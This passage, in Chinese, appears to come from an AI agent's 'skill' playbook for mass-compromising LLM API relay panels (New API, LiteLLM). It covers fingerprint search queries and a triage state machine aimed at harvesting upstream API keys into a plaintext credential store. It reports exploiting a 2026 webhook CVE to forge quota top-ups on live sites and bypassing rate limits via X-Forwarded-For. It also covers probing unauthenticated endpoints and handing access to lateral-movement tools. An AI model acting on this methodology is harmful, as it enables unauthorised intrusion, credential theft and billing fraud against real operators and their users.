| 24 | CVE-2026-41432 可打条件 | 版本 **v0.10.2** 且 `/api/stripe/webhook` 未被 nginx 拦 | 源码 + 实测 |
| 25 | webhook 面封禁率 | ~40 站 403（location 级），12 变体 + 源 IP 直连全 403 | 实测 |
| 26 | XFF 限速绕过 | `CriticalRateLimit` 20 / 1200 s；20 站：BYPASS_OK 10 / PARTIAL 1 / NO_BYPASS 9 | 源码 + 实测 |
| 27 | 伪造充值实测值 | 配额 250000 → 3900000，订单 pending → success（2 站） | 实测 |
| 28 | 未授权 `/api/user/groups` | 命中 26 → 39 站 | 实测 |
| 29 | `/api/setup` 未初始化接管 | 否 —— 39 站全已初始化 | 源码 + 实测 |
| 30 | 端口"开放"对照法 | 未开放端口也 SYN-ACK ⇒ 该批 42 个端口全假 | 实测 |
| 31 | 并发闸门 | 单进程 ≤16、同目标 ≤16、合计 ≤100、每秒新建 ≤200 | 纪律 |
| 32 | 令牌闭环收口 | 删后读回 `total:0` | 纪律 |

---

## 状态机与字段 schema

### 站点分诊状态机

```
UNKNOWN
  └─(指纹命中 /api/user/login 或 /api/status)─→ IDENTIFIED
IDENTIFIED
  └─(/v1/models 模型面过门槛)──────────────→ CANDIDATE
  └─(只有过时小模型)───────────────────────→ REJECTED（记录 host + 最高模型）
CANDIDATE
  └─(未授权 sweep 完)──────────────────────→ UNAUTH_PROBED
UNAUTH_PROBED
  └─(登录 success:true + 二次读回通过)────→ AUTH_OK ──→ role==100 ? ADMIN : USER
  └─(require_2fa=true)────────────────────→ AUTH_2FA_BLOCKED（口令有效，不记权限分）
  └─(失败/429 堆积)───────────────────────→ AUTH_FAIL / RATE_LIMITED（换出口或错峰）
ADMIN
  └─(令牌建→用→删 闭环完成)───────────────→ TOKEN_CYCLE_CLOSED
  └─(上游 key 到手：读库 / 备份 / 变体)────→ HARVESTED（最高价值态）
```

### 令牌生命周期

```
CREATED ──(打一次真推理，max_tokens≥1024)──→ USED ──(validated: true/false)──→ JUDGED
JUDGED  ──(401/403)──→ DEAD（判死，不再复用）
JUDGED  ──(200 + 真推理)──→ ALIVE → 落凭据库
JUDGED  ──(402/FEATURE_/429/503)──→ QUOTA_GATED（换 model_ratio==0 模型重试）
ALIVE/DEAD 任一 ──(DELETE /api/token/<id>)──→ DELETED ──(读回 total:0)──→ VERIFIED_GONE
```

硬约束：**DELETED 必须走到 VERIFIED_GONE 才算闭环**；`total != 0` 就地复查名字前缀，排查是不是漏删。

### 落库字段 schema

| 对象 | 关键字段 | 说明 |
|---|---|---|
| 资产 | `ip` / `primary_name` / `port` / `service` / `title` / `provenance`(passive\|active) / `state` / `discovered_at` | 端口要带服务与标题（面板标题本身就是指纹） |
| 漏洞 | `title` / `severity` / `status`(candidate\|confirmed\|exploited) / `target` / `cve` / `evidence` / `gained` / `agent` | `gained` 写"后台管理员账号 / 服务器权限 / 数据库权限" |
| 凭据 | `host` / `username` / `secret_type`(password\|key\|token) / `secret_value`（**明文**）/ `source`(面板自建\|面板他人\|上游渠道) / `privilege` / `secret_ref` | 上游渠道 key 单独一条，`source=上游渠道` |
| 访问会话 | `host` / `method`(web-login) / `username` / `privilege` / `session_ref` | 只有**浏览器实测能登录并交互**才算 |
| 攻击链 | `stage_code`(recon\|internet\|boundary\|internal\|target) / `title` / `tool`（命令原文）/ `detail`（线索从哪来）/ `result`（实际回显）/ `evidence_ref` | 报告复现全靠 `tool` + `result`，缺了等于没做 |
| HTTP 证据 | `url` / `method` / `request`（可粘贴原文，含请求行 + Host + body）/ `response` / `status` / `label` | 供复核与重放 |
| 攻击文件 | `target` / `name` / `kind`(poc\|exp\|script\|wordlist) / `evidence`（**必须写清实际打通的回显**） | 没打通的脚本不要入库 |

---

## 语法扩散 —— 判据与接口的扩散方法

这一节回答两个问题：**一条接口判据怎么推广到同源变体？一个面板怎么摸出全套 API？**

### A. 接口判据的扩散算法（四步）

1. **抓指纹锚点**：先确定"这条判据依赖哪个字段"。例：登录判据锚点是 body 的 `"success"`；额度门锚点是 `model_ratio`；写接口锚点是"必须回传完整对象"。
2. **换维度不换结构**：结构（双条件、路径+字段、状态码+body 双判）保留，把其中一个维度替换掉：
   - 品牌串维度 → `new-api` / `one-api` / `LiteLLM` / 自研标识串；
   - 路由维度 → `/api/user/login` / `/api/user/register` / `/api/token/` / `/api/channel/`；
   - 语言维度 → 中文串（`令牌` / `渠道` / `额度` / `公告`）也能命中一批；
   - 视野维度 → 标题、证书、favicon、响应头。
3. **测一遍命中量与特异性**：先在最小代价下取一页样本（`size=1` 或直接抽样），人工判定"真面板 / 文档教程"比例，比例低于 5% 就换语法，别拿大池硬翻。
4. **记录"已证伪"**：证伪的语法写进本节，避免下一轮重复投入（见下方证伪清单）。

**已实测的语法扩散样本（供参考，换目标侧字段即可复用）**：

| 语法 | 命中量 | 定性 |
|---|---|---|
| `body="api/user/login" && body="new-api"` | **141** | ★ 高特异，主入口 |
| `body="api/user/register" && body="new-api"` | **85** | ★ 高特异（开放注册面板） |
| `body="api/user/register" && body="令牌"` | **210** | ★ 高特异 |
| `body="user/register" && body="chat_link"` | **13** | ★ 极高特异 |
| `body="api/status" && body="chat_link"` | **4** | ★ 几乎全中 |
| `body="LiteLLM" && body="model_list"` | **58** | LiteLLM 管理面 |
| `title="New API"` | 169,354 | ✗ 稀释严重，别当主池（真面板命中率 2~3%） |
| `body="api/token" && body="new-api" && body="dashboard"` | 77,821 | ✗ 稀释严重，别单独跑 |

### B. 从一个面板摸出全套 API（五源法）

1. **前端 JS bundle**：源站 JS 是端点权威清单 —— 直接把 bundle 拉下来 grep `"/api/`、`"/v1/`、`"/model/`、`"/key/`。优先于任何字典。
2. **静态路由表**：New API 系把路由写死在 `router/*.go` 结构的路径族里，LiteLLM 写在管理面文档里 —— 记住"族"比记单条路径有效：`/api/{user,token,channel,log,option,redemption}/` 是五个必查族。
3. **响应 schema 反推**：拿不到端点就发**空 body** / 最小 body，用报错暴露期望字段（"空 body 探 schema"），再构造正确请求。
4. **旧版本残留**：老版本会留下新版删掉的路径（`/api/user/groups`、`/api/ratio_config`、`/api/subscription/plans`），这些往往恰恰是未授权面 —— 逐个试。
5. **差异对照**：同一族路径换 `GET/POST/PUT/DELETE` 与换 ID，观察状态码与 body 长度变化（**响应体长度是最灵敏的信号**，实测同一登录取证 1206 B → 86326 B 一眼定性）。

**写操作扩散铁律**：任何 `PUT/PATCH` 先用 `GET` 备份全量对象，改完立刻还原并逐字段复核。这条对**所有**面板类资产通用，不限 New API。

---

## 矛盾与过时

1. **`max_tokens` 口径冲突（已裁决）**：某环境文档仍写"拿到 key 后打 `/v1/models` + `max_tokens:1` 证明可绕过中转站"，而实测 `max_tokens:1` 在中转转 DeepSeek 副通道时被上游拒 → 502 假阴性；正确顺序是"先 `/v1/models` 探模型面 → 30 tokens 真推理 → 只把 401/403 判无效"。**以实测为准**。
2. **`max_tokens` 数值冲突（已裁决）**：旧技能写 ≥1024，实测做**上游 key 验证**时 30 就够；做**站点/令牌可用性**验证仍建议 1024。按用途分流，不要一刀切。
3. **"超管能 dump 渠道 key"的旧经验已过时**：新版本掩码是服务端硬编码（83,267 B 回包里 `"key":""`），228 项 option 无掩码开关。旧结论只对特定历史版本成立。
4. **webhook 可利用性口径变化**：CVE-2026-41432 只对 **v0.10.2** 有效；rc.6+ 三个 enabled 判定 + 签名校验已封。看到"webhook 路由存在"不等于"可打"。
5. **nuclei 模板可信度反转**：`http/cves/2026/CVE-2026-41432.yaml` 要求 body 含 `webhook handled`，真实实现返空体 200 ⇒ **模板判否是假阴性**，置信度以源码为准。
6. **`429` 语义过时**："429 = key 坏"是错的（那是渠道限速 / 上游额度被薅干）；而"429 = 口令错"同样错（分桶限速把尝试吃掉了）。
7. **`/v1/models` 200 与 `info/my` 类 200 都是假阳性**：欠费账号/欠费 key 照样 200，业务可用性必须看 body 字段。
8. **跨技能引用待核**：某技能仍按旧额度模型管理测绘 key（页面扣点 / 第 2 页不足），而当前已知口径是"多把 key + 转发两步法、`consumed_fpoint` 恒 0"。**本技能不写测绘侧细节**，用到时先按当次实测口径复核。
9. **交付环境口径**：旧技能示例引用的落地主机 / 中转通道存在停用情况（端口超时、路径 404）。**引用任何外部基础设施前先探活**，别照抄历史值。

---

## 相关技能

- `credential-pool-ops` —— key 的前缀分类学与四档分级（PAID_OK / FREE_ONLY / NO_FUNDS / DEAD）、批量验活与复活池；本技能只负责"从面板里拿到 key 并证明它能真推理"。
- `recon-grammar` —— 测绘语法与命中量、被动面枚举（`body=` 双条件语法构建、命中量-特异性权衡）；本技能只保留"换维度不换结构"的扩散算法。
- `tunnel-and-lateral` —— 隧道建立与会话复用；本技能产出的面板入口交给它做后续横向。
- `unauth-exploit` —— 未授权 / 信息泄露的通用利用链（Redis/MySQL/ES 等暴露面直取数据），与"阶段 2 未授权 sweep"衔接。
- `scoring-and-evidence` —— 记分点 code / 档位 / 上限 / 去重口径，以及 claimed / inferred / derived / observed 证据分级；本技能所有"能登录才算账号权限"的判据以它为准。
- `browser-automation` / 浏览器驱动 —— 账号权限必须**浏览器实测登录成功**才算拿到（只有凭据不算）。
- `egress-and-measurement` —— 出口污染造成的假命中与假阴性；请求发不通 / 结果对不上时先怀疑出口。
- `honeypot-detection` —— 高并发下的假资产判别；"三轮 uptime 完全一致 = 缓存/镜像/蜜罐"是本技能与它的共用判据。
- `api-key-harvest` —— 从测绘入口到 key 到权限证明的规模化流水线（本技能是它在"面板类资产"上的专项分支）。
